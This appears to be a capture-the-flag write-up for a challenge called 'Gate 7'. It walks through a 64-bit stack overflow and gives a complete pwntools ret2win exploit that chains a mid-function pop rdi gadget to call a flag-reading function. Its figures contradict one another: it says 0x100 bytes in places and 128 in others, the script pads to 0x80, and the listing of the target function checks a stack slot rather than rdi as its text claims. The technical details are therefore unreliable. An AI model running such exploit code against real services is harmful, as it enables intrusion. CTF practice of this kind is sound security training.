---
title: Gate 7 - ret2win with a Hidden pop rdi Gadget
tags:
  - ctf
  - pwn
  - stack-overflow
  - ret2win
  - exact-read
  - wolvctf
status: complete
updated: 2026-11-22
---

# 07 - Gate 7

**Service:** `nc gate7.wolvctf-2026.kctf.cloud 1337`
**Files:** `dis.tar (9).gz` → `gate7`
**Flag:** `wctf{p0p_rd1_ret_th3_gate_1s_0p3n}`

> [!abstract] One-line summary
> A 48-byte buffer is filled with exactly 128 bytes by a `read_full` helper. We return into `pop rdi; ret` hidden inside a function called `gadget`, set `rdi = 0xc0ffee`, and call `open_gate`.

## 1. Recon

```bash
$ file gate7
ELF 64-bit, dynamically linked, not stripped

$ checksec --file=gate7
RELRO           STACK CANARY      NX            PIE
Partial RELRO   No canary found   NX enabled    No PIE
```

Same friendly profile as Blue Market: no canary, no PIE.

Symbols:

```text
401146  read_full
401202  gadget
40120b  open_gate
4012d6  main
```

## 2. `read_full` - why the payload must be exactly 128 bytes

```asm
read_full(fd, buf, count):
    total = 0
    while total < count:
        n = read(fd, buf + total, count - total)
        if n <= 0: return -1
        total += n
    return total
```

It **loops until the full count is read**. So if we send fewer than 128 bytes, the program blocks waiting for more. Our exploit payload must be padded to exactly `0x100` bytes.

> [!note] Difference from `read()` directly
> A plain `read(0, buf, 0x100)` returns as soon as *some* bytes arrive. `read_full` refuses to return until it has all 128. This matters for how you stage input.

## 3. `open_gate` - the target

```asm
40120b <open_gate>:
  cmp QWORD [rbp-0x98], 0xc0ffee
  jne 4012c9                       ; "Access denied."
  open("/flag", 0)
  if fd < 0: perror("open /flag"); exit(1)
  read(fd, buf, 0x80)
  write(1, buf, n)
  exit(0)
```

So:

- it needs `rdi == 0xc0ffee`;
- it opens the **absolute** path `/flag`, not `./flag.txt` - locally we need `/flag` to exist (or we just accept the `open /flag: No such file or directory` message, which still proves the chain worked);
- it exits, so no continuation chain.

## 4. `gadget` - read carefully

```asm
401202 <gadget>:
  push rbp           ; 55
  mov  rbp, rsp      ; 48 89 e5
401206: pop rdi      ; 5f     <-- the useful part
401207: ret          ; c3
401208: nop
401209: pop rbp
40120a: ret
```

If you return to `gadget` (0x401202), the prologue runs first: `push rbp; mov rbp,rsp`, then `pop rdi` pops the **saved rbp**, not our controlled qword. That is not what we want.

The correct address is **0x401206**, in the middle of the symbol - directly at `pop rdi; ret`.

> [!important] Lesson
> A symbol name is a hint, not a guarantee. Gadgets can start mid-function and even mid-instruction. Always look at the bytes.

## 5. `main` - the overflow

```asm
sub rsp, 0x30
lea  rax, [rbp-0x30]
mov  edx, 0x80        ; 128 bytes
call read_full
```

Buffer at `rbp-0x30` (48 bytes). Offset to saved RIP:

```text
0x30 + 8 = 0x38 = 56 bytes
```

## 6. The chain

```text
'A' * 0x30        48-byte buffer
'B' * 8           saved rbp
0x401206          pop rdi ; ret
0xc0ffee          argument
0x401207          ret  (alignment)
0x40120b          open_gate
padding to 0x100  read_full insists on 128 bytes
```

The extra `ret` at `0x401207` fixes 16-byte alignment for the `open`/`write` calls inside glibc.

## 7. Full PoC

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'warn'

HOST = 'gate7.wolvctf-2026.kctf.cloud'
PORT = 1337

POP_RDI   = 0x401206
RET       = 0x401207
OPEN_GATE = 0x40120b
MAGIC     = 0xc0ffee

payload  = b'A' * 0x30
payload += b'B' * 8
payload += p64(POP_RDI)
payload += p64(MAGIC)
payload += p64(RET)
payload += p64(OPEN_GATE)
payload = payload.ljust(0x80, b'\x00')   # exactly 128 bytes

io = remote(HOST, PORT)
io.recvuntil(b'Gate 7 keypad. Enter access code:')
io.send(payload)
print(io.recvall(timeout=5).decode().strip())
```

## 8. Output

```text
wctf{p0p_rd1_ret_th3_gate_1s_0p3n}
```

Locally, without `/flag`, the output was:

```text
open /flag: No such file or directory
```

That still confirms the chain reached `open_gate` with the correct argument.

## 9. Lessons

- `read_full`-style helpers change how you size and stage payloads.
- Always disassemble the *inside* of a helper function named `gadget` - the useful instructions may not start at its symbol.
- If a win function opens an absolute path, create that path locally with `sudo tee /flag` to test end-to-end.
- The `pop rdi; ret` + magic-value pattern appears in three of these seven challenges. It is the bread and butter of ret2win.

## Next

[[08 - Linker Lite]] - what to do when there is **no** win function and **no** address leak.
